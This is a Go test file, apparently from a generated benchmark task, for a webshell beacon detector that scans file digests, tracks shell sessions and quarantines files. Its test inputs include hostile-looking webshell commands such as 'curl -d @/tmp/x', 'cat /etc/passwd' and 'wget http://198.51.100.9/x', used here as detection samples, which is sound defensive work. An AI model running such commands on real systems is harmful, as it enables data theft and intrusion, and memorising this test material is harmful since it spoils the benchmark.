package task

import (
	"errors"
	"slices"
	"sync"
	"testing"

	impl "gsb/batch68-go-security-webshell-beacon"
)

func testBeaconConfig() impl.Config {
	return impl.Config{
		MaxFiles:       6,
		MaxSessions:    4,
		MaxCommands:    4,
		MaxAlerts:      4,
		BeaconCommands: 3,
		MaxScan:        32,
	}
}

func newBeaconDetector(t *testing.T) *impl.WebshellBeaconDetector {
	t.Helper()
	return impl.NewWebshellBeaconDetector(testBeaconConfig())
}

func registerFile(t *testing.T, detector *impl.WebshellBeaconDetector, path, digest string, size int64) impl.FileView {
	t.Helper()
	view, err := detector.RegisterFile(impl.FileSpec{Path: path, Digest: digest, Size: size})
	if err != nil {
		t.Fatalf("RegisterFile(%s): %v", path, err)
	}
	return view
}

func scanFile(t *testing.T, detector *impl.WebshellBeaconDetector, path, digest string) impl.ScanReceipt {
	t.Helper()
	receipt, err := detector.ScanFile(path, digest)
	if err != nil {
		t.Fatalf("ScanFile(%s, %s): %v", path, digest, err)
	}
	checkBeaconScanned(t, receipt.Scanned, detector.Config().MaxScan)
	return receipt
}

func startSession(t *testing.T, detector *impl.WebshellBeaconDetector, session, path string) impl.SessionView {
	t.Helper()
	view, err := detector.StartSession(session, path)
	if err != nil {
		t.Fatalf("StartSession(%s, %s): %v", session, path, err)
	}
	return view
}

func recordCommand(t *testing.T, detector *impl.WebshellBeaconDetector, session, command string) impl.CommandReceipt {
	t.Helper()
	receipt, err := detector.RecordCommand(session, command)
	if err != nil {
		t.Fatalf("RecordCommand(%s, %s): %v", session, command, err)
	}
	checkBeaconScanned(t, receipt.Scanned, detector.Config().MaxScan)
	return receipt
}

func quarantineFile(t *testing.T, detector *impl.WebshellBeaconDetector, path string) impl.QuarantineReceipt {
	t.Helper()
	receipt, err := detector.QuarantineFile(path)
	if err != nil {
		t.Fatalf("QuarantineFile(%s): %v", path, err)
	}
	return receipt
}

func releaseFile(t *testing.T, detector *impl.WebshellBeaconDetector, path string) impl.QuarantineReceipt {
	t.Helper()
	receipt, err := detector.ReleaseFile(path)
	if err != nil {
		t.Fatalf("ReleaseFile(%s): %v", path, err)
	}
	return receipt
}

func sweepFiles(t *testing.T, detector *impl.WebshellBeaconDetector) impl.SweepReport {
	t.Helper()
	report, err := detector.SweepFiles()
	if err != nil {
		t.Fatalf("SweepFiles: %v", err)
	}
	checkBeaconScanned(t, report.Scanned, detector.Config().MaxScan)
	return report
}

func checkBeaconScanned(t *testing.T, scanned, max int) {
	t.Helper()
	if scanned < 1 || scanned > max {
		t.Fatalf("operation scanned %d entries, want between 1 and %d", scanned, max)
	}
}

func wantBeaconStrings(t *testing.T, what string, got, want []string) {
	t.Helper()
	if want == nil {
		if len(got) != 0 {
			t.Fatalf("%s = %v, want none", what, got)
		}
		return
	}
	if !slices.Equal(got, want) {
		t.Fatalf("%s = %v, want %v", what, got, want)
	}
}

func TestNewDetectorReportsEmptyState(t *testing.T) {
	detector := impl.NewWebshellBeaconDetector(testBeaconConfig())
	if got := detector.Config(); got != testBeaconConfig() {
		t.Fatalf("Config() = %+v, want %+v", got, testBeaconConfig())
	}
	if got := detector.Generation(); got != 0 {
		t.Fatalf("Generation() = %d, want 0", got)
	}
	if got := detector.Files(); len(got) != 0 {
		t.Fatalf("Files() = %v, want none", got)
	}
	if view, ok := detector.File("f1"); ok || view.Path != "" {
		t.Fatalf("File(f1) = %+v/%v, want an unknown file", view, ok)
	}
	if got := detector.Sessions(); len(got) != 0 {
		t.Fatalf("Sessions() = %v, want none", got)
	}
	if view, ok := detector.Session("s1"); ok || view.Session != "" {
		t.Fatalf("Session(s1) = %+v/%v, want an unknown session", view, ok)
	}
	if got := detector.Alerts(); len(got) != 0 {
		t.Fatalf("Alerts() = %v, want none", got)
	}
	if got := detector.QuarantinedFiles(); len(got) != 0 {
		t.Fatalf("QuarantinedFiles() = %v, want none", got)
	}
	if got := detector.Summary(); got != (impl.Summary{}) {
		t.Fatalf("Summary() = %+v, want zero shape", got)
	}
	if got := detector.Stats(); got != (impl.Stats{}) {
		t.Fatalf("Stats() = %+v, want zero counters", got)
	}
	if got := detector.LastScan(); got != (impl.ScanReceipt{}) {
		t.Fatalf("LastScan() = %+v, want zero", got)
	}
	if got := detector.LastRequest(); got != (impl.RequestVerdict{}) {
		t.Fatalf("LastRequest() = %+v, want zero", got)
	}
	if got := detector.LastQuarantine(); got != (impl.QuarantineReceipt{}) {
		t.Fatalf("LastQuarantine() = %+v, want zero", got)
	}
	if got := detector.LastSweep(); got != (impl.SweepReport{}) {
		t.Fatalf("LastSweep() = %+v, want zero", got)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate() on an empty detector: %v", err)
	}
}

func TestConfigureBoundsAndReconfigure(t *testing.T) {
	detector := newBeaconDetector(t)
	registerFile(t, detector, "f1", "h1", 1024)
	registerFile(t, detector, "f2", "h2", 2048)
	tight := testBeaconConfig()
	tight.MaxFiles = 1
	if err := detector.Configure(tight); !errors.Is(err, impl.ErrConfig) {
		t.Fatalf("Configure below the file count = %v, want ErrConfig", err)
	}
	if got := detector.Config(); got != testBeaconConfig() {
		t.Fatalf("Config() after a rejected configure = %+v, want the original bounds", got)
	}
	wide := impl.Config{
		MaxFiles:       5,
		MaxSessions:    5,
		MaxCommands:    5,
		MaxAlerts:      5,
		BeaconCommands: 3,
		MaxScan:        40,
	}
	if err := detector.Configure(wide); err != nil {
		t.Fatalf("Configure(%+v): %v", wide, err)
	}
	if got := detector.Config(); got != wide {
		t.Fatalf("Config() = %+v, want %+v", got, wide)
	}
	view := registerFile(t, detector, "f3", "h3", 4096)
	if view != (impl.FileView{Path: "f3", Digest: "h3", Verdict: impl.VerdictClean, Revision: 3}) {
		t.Fatalf("RegisterFile(f3) = %+v, want the third revision", view)
	}
	if err := detector.Configure(impl.Config{}); !errors.Is(err, impl.ErrConfig) {
		t.Fatalf("Configure with zero bounds = %v, want ErrConfig", err)
	}
	if err := detector.Configure(impl.Config{
		MaxFiles:       5,
		MaxSessions:    5,
		MaxCommands:    5,
		MaxAlerts:      5,
		BeaconCommands: -1,
		MaxScan:        40,
	}); !errors.Is(err, impl.ErrConfig) {
		t.Fatalf("Configure with a negative beacon count = %v, want ErrConfig", err)
	}
	if got := detector.Config(); got != wide {
		t.Fatalf("Config() after rejected configures = %+v, want %+v", got, wide)
	}
	stats := detector.Stats()
	if stats.Registered != 3 || stats.Rejected != 3 || stats.Files != 3 || stats.Revision != 3 {
		t.Fatalf("Stats() = %+v, want three registrations and three rejections", stats)
	}
	if got := detector.Generation(); got != 3 {
		t.Fatalf("Generation() = %d, want 3", got)
	}
}

func TestRegisterFileIndexesDigests(t *testing.T) {
	detector := newBeaconDetector(t)
	if view := registerFile(t, detector, "f1", "h1", 1024); view != (impl.FileView{Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Revision: 1}) {
		t.Fatalf("RegisterFile(f1) = %+v, want the first revision", view)
	}
	registerFile(t, detector, "f2", "h2", 2048)
	registerFile(t, detector, "f3", "h3", 4096)
	if view, ok := detector.File("f1"); !ok || view != (impl.FileView{Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Revision: 1}) {
		t.Fatalf("File(f1) = %+v/%v, want the registered file", view, ok)
	}
	wantBeaconStrings(t, "Files()", detector.Files(), []string{"f1", "f2", "f3"})
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "f1", Digest: "h1", Size: 1024}); !errors.Is(err, impl.ErrDuplicateFile) {
		t.Fatalf("repeated RegisterFile = %v, want ErrDuplicateFile", err)
	}
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "", Digest: "h4", Size: 1}); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("RegisterFile with an empty path = %v, want ErrArgument", err)
	}
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "f4", Digest: "", Size: 1}); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("RegisterFile with an empty digest = %v, want ErrArgument", err)
	}
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "f4", Digest: "h4", Size: -1}); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("RegisterFile with a negative size = %v, want ErrArgument", err)
	}
	stats := detector.Stats()
	if stats.Registered != 3 || stats.Rejected != 4 || stats.Files != 3 || stats.Revision != 3 {
		t.Fatalf("Stats() = %+v, want three registrations and four rejections", stats)
	}
	small := impl.NewWebshellBeaconDetector(impl.Config{
		MaxFiles:       2,
		MaxSessions:    2,
		MaxCommands:    4,
		MaxAlerts:      2,
		BeaconCommands: 3,
		MaxScan:        16,
	})
	registerFile(t, small, "a", "ha", 1)
	registerFile(t, small, "b", "hb", 1)
	if _, err := small.RegisterFile(impl.FileSpec{Path: "c", Digest: "hc", Size: 1}); !errors.Is(err, impl.ErrFileLimit) {
		t.Fatalf("RegisterFile past the file capacity = %v, want ErrFileLimit", err)
	}
	if got := small.Stats().Rejected; got != 1 {
		t.Fatalf("Stats().Rejected = %d, want 1", got)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestScanFileJudgesDigestAndRaisesAlert(t *testing.T) {
	detector := newBeaconDetector(t)
	registerFile(t, detector, "f1", "h1", 1024)
	first := scanFile(t, detector, "f1", "h1")
	first.Scanned = 0
	if first != (impl.ScanReceipt{Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Revision: 2}) {
		t.Fatalf("ScanFile(f1, h1) = %+v, want the known digest to be clean", first)
	}
	second := scanFile(t, detector, "f1", "h1")
	second.Scanned = 0
	if second != (impl.ScanReceipt{Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Revision: 3}) {
		t.Fatalf("repeated ScanFile(f1, h1) = %+v, want a clean second scan", second)
	}
	if view, ok := detector.File("f1"); !ok || view != (impl.FileView{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Scans: 2, Revision: 3,
	}) {
		t.Fatalf("File(f1) = %+v/%v, want two clean scans", view, ok)
	}
	third := scanFile(t, detector, "f1", "h9")
	third.Scanned = 0
	if third != (impl.ScanReceipt{Path: "f1", Digest: "h9", Verdict: impl.VerdictMalicious, Revision: 4}) {
		t.Fatalf("ScanFile(f1, h9) = %+v, want an unknown digest to be malicious", third)
	}
	if view, ok := detector.File("f1"); !ok || view != (impl.FileView{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictMalicious, Scans: 3, Revision: 4,
	}) {
		t.Fatalf("File(f1) = %+v/%v, want the malicious verdict retained", view, ok)
	}
	if got := detector.Alerts(); !slices.Equal(got, []impl.AlertView{{Path: "f1", Digest: "h9", Verdict: impl.VerdictMalicious}}) {
		t.Fatalf("Alerts() = %+v, want one alert for the unknown digest", got)
	}
	fourth := scanFile(t, detector, "f1", "h9")
	fourth.Scanned = 0
	if fourth != (impl.ScanReceipt{Path: "f1", Digest: "h9", Verdict: impl.VerdictMalicious, Revision: 5}) {
		t.Fatalf("repeated ScanFile(f1, h9) = %+v, want the verdict retained", fourth)
	}
	if got := len(detector.Alerts()); got != 1 {
		t.Fatalf("len(Alerts()) = %d, want the alert not duplicated", got)
	}
	stats := detector.Stats()
	if stats.Registered != 1 || stats.Scans != 4 || stats.Alerts != 1 || stats.Files != 1 || stats.Scanned != 1 || stats.Revision != 5 {
		t.Fatalf("Stats() = %+v, want four scans and one alert", stats)
	}
	if got := detector.LastScan(); got != (impl.ScanReceipt{Path: "f1", Digest: "h9", Verdict: impl.VerdictMalicious, Revision: 5}) {
		t.Fatalf("LastScan() = %+v, want the last malicious scan", got)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestReplaceFileRebaselinesDigest(t *testing.T) {
	detector := newBeaconDetector(t)
	registerFile(t, detector, "f1", "h1", 1024)
	scanFile(t, detector, "f1", "h9")
	view, err := detector.ReplaceFile("f1", "h2")
	if err != nil {
		t.Fatalf("ReplaceFile(f1, h2): %v", err)
	}
	if view != (impl.FileView{Path: "f1", Digest: "h2", Verdict: impl.VerdictClean, Scans: 1, Revision: 3}) {
		t.Fatalf("ReplaceFile(f1, h2) = %+v, want the sanctioned digest at revision 3", view)
	}
	if got, ok := detector.File("f1"); !ok || got != view {
		t.Fatalf("File(f1) = %+v/%v, want the replaced digest", got, ok)
	}
	if _, err := detector.ReplaceFile("ghost", "h2"); !errors.Is(err, impl.ErrUnknownFile) {
		t.Fatalf("ReplaceFile for an unknown path = %v, want ErrUnknownFile", err)
	}
	if _, err := detector.ReplaceFile("f1", ""); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("ReplaceFile with an empty digest = %v, want ErrArgument", err)
	}
	stats := detector.Stats()
	if stats.Replaced != 1 || stats.Scans != 1 || stats.Alerts != 1 || stats.Rejected != 2 || stats.Revision != 3 {
		t.Fatalf("Stats() = %+v, want one replacement and two rejections", stats)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestScanRequestBlocksBeaconSession(t *testing.T) {
	detector := newBeaconDetector(t)
	registerFile(t, detector, "f1", "h1", 1024)
	view := startSession(t, detector, "s1", "f1")
	if view != (impl.SessionView{Session: "s1", Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Open: true, Revision: 2}) {
		t.Fatalf("StartSession(s1, f1) = %+v, want an open clean session", view)
	}
	for i, command := range []string{"id", "ls -la", "curl -d @/tmp/x"} {
		receipt := recordCommand(t, detector, "s1", command)
		receipt.Scanned = 0
		want := impl.CommandReceipt{Session: "s1", Path: "f1", Commands: i + 1, Verdict: impl.VerdictClean, Revision: uint64(i + 3)}
		if i == 2 {
			want.Verdict = impl.VerdictMalicious
		}
		if receipt != want {
			t.Fatalf("RecordCommand(s1, %s) = %+v, want %+v", command, receipt, want)
		}
	}
	if got := detector.Alerts(); !slices.Equal(got, []impl.AlertView{{Path: "f1", Session: "s1", Digest: "h1", Verdict: impl.VerdictMalicious, Commands: 3}}) {
		t.Fatalf("Alerts() = %+v, want one beacon alert", got)
	}
	blocked := impl.RequestSample{Path: "f1", Command: "GET /upload", Peer: "203.0.113.9"}
	verdict, err := detector.ScanRequest(blocked)
	if err != nil {
		t.Fatalf("ScanRequest: %v", err)
	}
	if verdict != (impl.RequestVerdict{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictMalicious, Reason: "beacon", Commands: 3, Revision: 5,
	}) {
		t.Fatalf("ScanRequest = %+v, want the beacon session to block the request", verdict)
	}
	closed, err := detector.CloseSession("s1")
	if err != nil {
		t.Fatalf("CloseSession(s1): %v", err)
	}
	if closed != (impl.SessionView{Session: "s1", Path: "f1", Digest: "h1", Commands: 3, Verdict: impl.VerdictMalicious, Revision: 6}) {
		t.Fatalf("CloseSession(s1) = %+v, want the closed session", closed)
	}
	retained, err := detector.ScanRequest(impl.RequestSample{Path: "f1", Command: "GET /index", Peer: "198.51.100.4"})
	if err != nil {
		t.Fatalf("ScanRequest after the close: %v", err)
	}
	if retained != (impl.RequestVerdict{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictMalicious, Reason: "retained", Cached: true, Commands: 3, Revision: 6,
	}) {
		t.Fatalf("ScanRequest after the close = %+v, want the alert retained", retained)
	}
	if got := detector.Summary(); got != (impl.Summary{Files: 1, Sessions: 1, Alerts: 1, Commands: 3, Revision: 6}) {
		t.Fatalf("Summary() = %+v, want one closed session and one alert", got)
	}
	stats := detector.Stats()
	if stats.Registered != 1 || stats.Requests != 2 || stats.SessionStarts != 1 || stats.Commands != 3 ||
		stats.Alerts != 1 || stats.Files != 1 || stats.Sessions != 1 || stats.CommandRows != 3 || stats.Revision != 6 {
		t.Fatalf("Stats() = %+v, want one session with three commands", stats)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestQuarantineFileSealsAndReleaseRestores(t *testing.T) {
	detector := newBeaconDetector(t)
	registerFile(t, detector, "f1", "h1", 1024)
	scanFile(t, detector, "f1", "h9")
	startSession(t, detector, "s1", "f1")
	recordCommand(t, detector, "s1", "whoami")
	recordCommand(t, detector, "s1", "uname -a")
	receipt := quarantineFile(t, detector, "f1")
	if receipt != (impl.QuarantineReceipt{Path: "f1", Quarantined: true, Sessions: 1, Alerts: 1, Revision: 6}) {
		t.Fatalf("QuarantineFile(f1) = %+v, want the sealed path at revision 6", receipt)
	}
	wantBeaconStrings(t, "QuarantinedFiles()", detector.QuarantinedFiles(), []string{"f1"})
	if view, ok := detector.File("f1"); !ok || view != (impl.FileView{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictMalicious, Quarantined: true, Scans: 1, Sessions: 1, Revision: 6,
	}) {
		t.Fatalf("File(f1) = %+v/%v, want the quarantined file", view, ok)
	}
	if _, err := detector.StartSession("s2", "f1"); !errors.Is(err, impl.ErrFileQuarantined) {
		t.Fatalf("StartSession against a quarantined path = %v, want ErrFileQuarantined", err)
	}
	verdict, err := detector.ScanRequest(impl.RequestSample{Path: "f1", Command: "GET /shell", Peer: "203.0.113.7"})
	if err != nil {
		t.Fatalf("ScanRequest against the quarantined path: %v", err)
	}
	if verdict != (impl.RequestVerdict{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictMalicious, Reason: "quarantined", Cached: true, Commands: 2, Revision: 6,
	}) {
		t.Fatalf("ScanRequest = %+v, want the quarantine marker to block", verdict)
	}
	released := releaseFile(t, detector, "f1")
	if released != (impl.QuarantineReceipt{Path: "f1", Quarantined: false, Sessions: 1, Alerts: 1, Revision: 7}) {
		t.Fatalf("ReleaseFile(f1) = %+v, want the marker lifted at revision 7", released)
	}
	wantBeaconStrings(t, "QuarantinedFiles() after release", detector.QuarantinedFiles(), nil)
	wantBeaconStrings(t, "Sessions() after release", detector.Sessions(), nil)
	if got := detector.Alerts(); len(got) != 0 {
		t.Fatalf("Alerts() after release = %+v, want none", got)
	}
	if view, ok := detector.File("f1"); !ok || view != (impl.FileView{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Scans: 1, Revision: 7,
	}) {
		t.Fatalf("File(f1) after release = %+v/%v, want the clean verdict", view, ok)
	}
	if got := detector.Summary(); got != (impl.Summary{Files: 1, Revision: 7}) {
		t.Fatalf("Summary() after release = %+v, want one released file", got)
	}
	stats := detector.Stats()
	if stats.Scans != 1 || stats.SessionStarts != 1 || stats.Commands != 2 || stats.Quarantines != 1 ||
		stats.Releases != 1 || stats.Alerts != 1 || stats.Revision != 7 {
		t.Fatalf("Stats() = %+v, want one quarantine and one release", stats)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestRejectMalformedFilesAndScans(t *testing.T) {
	detector := newBeaconDetector(t)
	registerFile(t, detector, "f1", "h1", 1024)
	if _, err := detector.ScanFile("ghost", "h1"); !errors.Is(err, impl.ErrUnknownFile) {
		t.Fatalf("ScanFile for an unknown path = %v, want ErrUnknownFile", err)
	}
	if _, err := detector.ScanFile("", "h1"); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("ScanFile with an empty path = %v, want ErrArgument", err)
	}
	if _, err := detector.ScanFile("f1", ""); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("ScanFile with an empty digest = %v, want ErrArgument", err)
	}
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "f1", Digest: "h1", Size: 1024}); !errors.Is(err, impl.ErrDuplicateFile) {
		t.Fatalf("repeated RegisterFile = %v, want ErrDuplicateFile", err)
	}
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "", Digest: "h2", Size: 1}); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("RegisterFile with an empty path = %v, want ErrArgument", err)
	}
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "f2", Digest: "", Size: 1}); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("RegisterFile with an empty digest = %v, want ErrArgument", err)
	}
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "f2", Digest: "h2", Size: -1}); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("RegisterFile with a negative size = %v, want ErrArgument", err)
	}
	if view, ok := detector.File("f1"); !ok || view.Scans != 0 || view.Verdict != impl.VerdictClean {
		t.Fatalf("File(f1) = %+v/%v, want the rejected scans to leave it untouched", view, ok)
	}
	stats := detector.Stats()
	if stats.Registered != 1 || stats.Scans != 0 || stats.Rejected != 7 || stats.Revision != 1 {
		t.Fatalf("Stats() = %+v, want one registration and seven rejections", stats)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestRejectMalformedSessionsAndCommands(t *testing.T) {
	detector := newBeaconDetector(t)
	registerFile(t, detector, "f1", "h1", 1024)
	registerFile(t, detector, "f2", "h2", 2048)
	if _, err := detector.StartSession("", "f1"); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("StartSession with an empty identifier = %v, want ErrArgument", err)
	}
	if _, err := detector.StartSession("s1", "ghost"); !errors.Is(err, impl.ErrUnknownFile) {
		t.Fatalf("StartSession against an unknown path = %v, want ErrUnknownFile", err)
	}
	startSession(t, detector, "s1", "f1")
	if _, err := detector.StartSession("s1", "f2"); !errors.Is(err, impl.ErrDuplicateSession) {
		t.Fatalf("repeated StartSession = %v, want ErrDuplicateSession", err)
	}
	if _, err := detector.RecordCommand("ghost", "id"); !errors.Is(err, impl.ErrUnknownSession) {
		t.Fatalf("RecordCommand for an unknown session = %v, want ErrUnknownSession", err)
	}
	if _, err := detector.RecordCommand("s1", ""); !errors.Is(err, impl.ErrArgument) {
		t.Fatalf("RecordCommand with an empty command = %v, want ErrArgument", err)
	}
	if _, err := detector.CloseSession("ghost"); !errors.Is(err, impl.ErrUnknownSession) {
		t.Fatalf("CloseSession for an unknown session = %v, want ErrUnknownSession", err)
	}
	closed, err := detector.CloseSession("s1")
	if err != nil {
		t.Fatalf("CloseSession(s1): %v", err)
	}
	if closed.Open || closed.Commands != 0 {
		t.Fatalf("CloseSession(s1) = %+v, want an empty closed session", closed)
	}
	if _, err := detector.RecordCommand("s1", "id"); !errors.Is(err, impl.ErrSessionClosed) {
		t.Fatalf("RecordCommand on a closed session = %v, want ErrSessionClosed", err)
	}
	if _, err := detector.CloseSession("s1"); !errors.Is(err, impl.ErrSessionClosed) {
		t.Fatalf("repeated CloseSession = %v, want ErrSessionClosed", err)
	}
	stats := detector.Stats()
	if stats.SessionStarts != 1 || stats.Commands != 0 || stats.Rejected != 8 || stats.Sessions != 1 || stats.Revision != 4 {
		t.Fatalf("Stats() = %+v, want one session and eight rejections", stats)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestRejectMalformedQuarantineAndRelease(t *testing.T) {
	detector := newBeaconDetector(t)
	registerFile(t, detector, "f1", "h1", 1024)
	registerFile(t, detector, "f2", "h2", 2048)
	if _, err := detector.QuarantineFile("ghost"); !errors.Is(err, impl.ErrUnknownFile) {
		t.Fatalf("QuarantineFile for an unknown path = %v, want ErrUnknownFile", err)
	}
	if _, err := detector.QuarantineFile("f1"); !errors.Is(err, impl.ErrNotMalicious) {
		t.Fatalf("QuarantineFile on a clean path = %v, want ErrNotMalicious", err)
	}
	if _, err := detector.ReleaseFile("f1"); !errors.Is(err, impl.ErrNotQuarantined) {
		t.Fatalf("ReleaseFile outside quarantine = %v, want ErrNotQuarantined", err)
	}
	if _, err := detector.ReleaseFile("ghost"); !errors.Is(err, impl.ErrUnknownFile) {
		t.Fatalf("ReleaseFile for an unknown path = %v, want ErrUnknownFile", err)
	}
	scanFile(t, detector, "f1", "h9")
	quarantineFile(t, detector, "f1")
	if _, err := detector.QuarantineFile("f1"); !errors.Is(err, impl.ErrAlreadyQuarantined) {
		t.Fatalf("repeated QuarantineFile = %v, want ErrAlreadyQuarantined", err)
	}
	stats := detector.Stats()
	if stats.Rejected != 5 || stats.Quarantines != 1 || stats.Alerts != 1 || stats.Files != 2 || stats.Revision != 4 {
		t.Fatalf("Stats() = %+v, want five rejections and one quarantine", stats)
	}
	if view, ok := detector.File("f1"); !ok || !view.Quarantined || view.Verdict != impl.VerdictMalicious {
		t.Fatalf("File(f1) = %+v/%v, want the quarantined file unchanged by the rejections", view, ok)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestFileAndSessionQuotas(t *testing.T) {
	cfg := impl.Config{
		MaxFiles:       2,
		MaxSessions:    1,
		MaxCommands:    4,
		MaxAlerts:      2,
		BeaconCommands: 3,
		MaxScan:        16,
	}
	detector := impl.NewWebshellBeaconDetector(cfg)
	registerFile(t, detector, "f1", "h1", 1024)
	registerFile(t, detector, "f2", "h2", 2048)
	if _, err := detector.RegisterFile(impl.FileSpec{Path: "f3", Digest: "h3", Size: 4096}); !errors.Is(err, impl.ErrFileLimit) {
		t.Fatalf("RegisterFile past the file capacity = %v, want ErrFileLimit", err)
	}
	scanFile(t, detector, "f1", "h9")
	startSession(t, detector, "s1", "f2")
	if _, err := detector.StartSession("s2", "f2"); !errors.Is(err, impl.ErrSessionLimit) {
		t.Fatalf("StartSession past the session capacity = %v, want ErrSessionLimit", err)
	}
	tight := cfg
	tight.MaxFiles = 1
	if err := detector.Configure(tight); !errors.Is(err, impl.ErrConfig) {
		t.Fatalf("Configure below the file count = %v, want ErrConfig", err)
	}
	wide := cfg
	wide.MaxFiles = 4
	wide.MaxSessions = 2
	if err := detector.Configure(wide); err != nil {
		t.Fatalf("Configure(%+v): %v", wide, err)
	}
	registerFile(t, detector, "f3", "h3", 4096)
	scanFile(t, detector, "f2", "h8")
	if _, err := detector.ScanFile("f3", "h7"); !errors.Is(err, impl.ErrAlertLimit) {
		t.Fatalf("ScanFile past the alert capacity = %v, want ErrAlertLimit", err)
	}
	stats := detector.Stats()
	if stats.Registered != 3 || stats.Rejected != 4 || stats.Files != 3 || stats.Alerts != 2 || stats.Sessions != 1 || stats.Revision != 6 {
		t.Fatalf("Stats() = %+v, want three files, two alerts and four rejections", stats)
	}
	if got := detector.Config(); got != wide {
		t.Fatalf("Config() = %+v, want %+v", got, wide)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestCommandBudgetScanBudgetAndSweep(t *testing.T) {
	cfg := impl.Config{
		MaxFiles:       4,
		MaxSessions:    3,
		MaxCommands:    3,
		MaxAlerts:      4,
		BeaconCommands: 2,
		MaxScan:        8,
	}
	detector := impl.NewWebshellBeaconDetector(cfg)
	registerFile(t, detector, "f1", "h1", 1024)
	registerFile(t, detector, "f2", "h2", 2048)
	scanFile(t, detector, "f1", "h1")
	scanFile(t, detector, "f2", "h2")
	report := sweepFiles(t, detector)
	report.Scanned = 0
	if report != (impl.SweepReport{Retired: 0, Kept: 2, Revision: 4}) {
		t.Fatalf("SweepFiles() = %+v, want two current rows at revision 4", report)
	}
	startSession(t, detector, "s1", "f1")
	first := recordCommand(t, detector, "s1", "id")
	first.Scanned = 0
	if first != (impl.CommandReceipt{Session: "s1", Path: "f1", Commands: 1, Verdict: impl.VerdictClean, Revision: 6}) {
		t.Fatalf("RecordCommand(s1, id) = %+v, want a clean first command", first)
	}
	second := recordCommand(t, detector, "s1", "cat /etc/passwd")
	second.Scanned = 0
	if second != (impl.CommandReceipt{Session: "s1", Path: "f1", Commands: 2, Verdict: impl.VerdictMalicious, Revision: 7}) {
		t.Fatalf("RecordCommand(s1, cat) = %+v, want the beacon threshold reached", second)
	}
	if _, err := detector.RecordCommand("s1", "wget http://198.51.100.9/x"); !errors.Is(err, impl.ErrCommandLimit) {
		t.Fatalf("RecordCommand past the command budget = %v, want ErrCommandLimit", err)
	}
	stats := detector.Stats()
	if stats.Scans != 2 || stats.SessionStarts != 1 || stats.Commands != 2 || stats.Sweeps != 1 ||
		stats.Rejected != 1 || stats.Alerts != 1 || stats.Files != 2 || stats.Sessions != 1 ||
		stats.CommandRows != 2 || stats.Scanned != 2 || stats.Revision != 7 {
		t.Fatalf("Stats() = %+v, want two commands and one sweep", stats)
	}
	if got := detector.Summary(); got != (impl.Summary{Files: 2, Sessions: 1, Alerts: 1, Commands: 2, Revision: 7}) {
		t.Fatalf("Summary() = %+v, want two files over one session", got)
	}
	if got := detector.LastSweep(); got != (impl.SweepReport{Scanned: 2, Retired: 0, Kept: 2, Revision: 4}) {
		t.Fatalf("LastSweep() = %+v, want the two current rows", got)
	}
	if err := detector.Validate(); err != nil {
		t.Fatalf("Validate(): %v", err)
	}
}

func TestCheckpointRoundTripKeepsDetector(t *testing.T) {
	source := newBeaconDetector(t)
	registerFile(t, source, "f1", "h1", 1024)
	registerFile(t, source, "f2", "h2", 2048)
	scanFile(t, source, "f1", "h1")
	scanFile(t, source, "f2", "h9")
	startSession(t, source, "s1", "f2")
	recordCommand(t, source, "s1", "whoami")
	recordCommand(t, source, "s1", "net user")
	quarantineFile(t, source, "f2")
	data, err := source.Snapshot()
	if err != nil {
		t.Fatalf("Snapshot: %v", err)
	}
	if len(data) < 2 {
		t.Fatalf("Snapshot returned %d bytes, want a complete payload", len(data))
	}
	fresh := impl.NewWebshellBeaconDetector(impl.Config{
		MaxFiles:       10,
		MaxSessions:    8,
		MaxCommands:    8,
		MaxAlerts:      8,
		BeaconCommands: 4,
		MaxScan:        64,
	})
	if err := fresh.Restore(data); err != nil {
		t.Fatalf("Restore: %v", err)
	}
	if got := fresh.Config(); got != testBeaconConfig() {
		t.Fatalf("Config() after restore = %+v, want the snapshot bounds %+v", got, testBeaconConfig())
	}
	wantBeaconStrings(t, "Files() after restore", fresh.Files(), []string{"f1", "f2"})
	if view, ok := fresh.File("f1"); !ok || view != (impl.FileView{
		Path: "f1", Digest: "h1", Verdict: impl.VerdictClean, Scans: 1, Revision: 3,
	}) {
		t.Fatalf("File(f1) after restore = %+v/%v, want the clean scan", view, ok)
	}
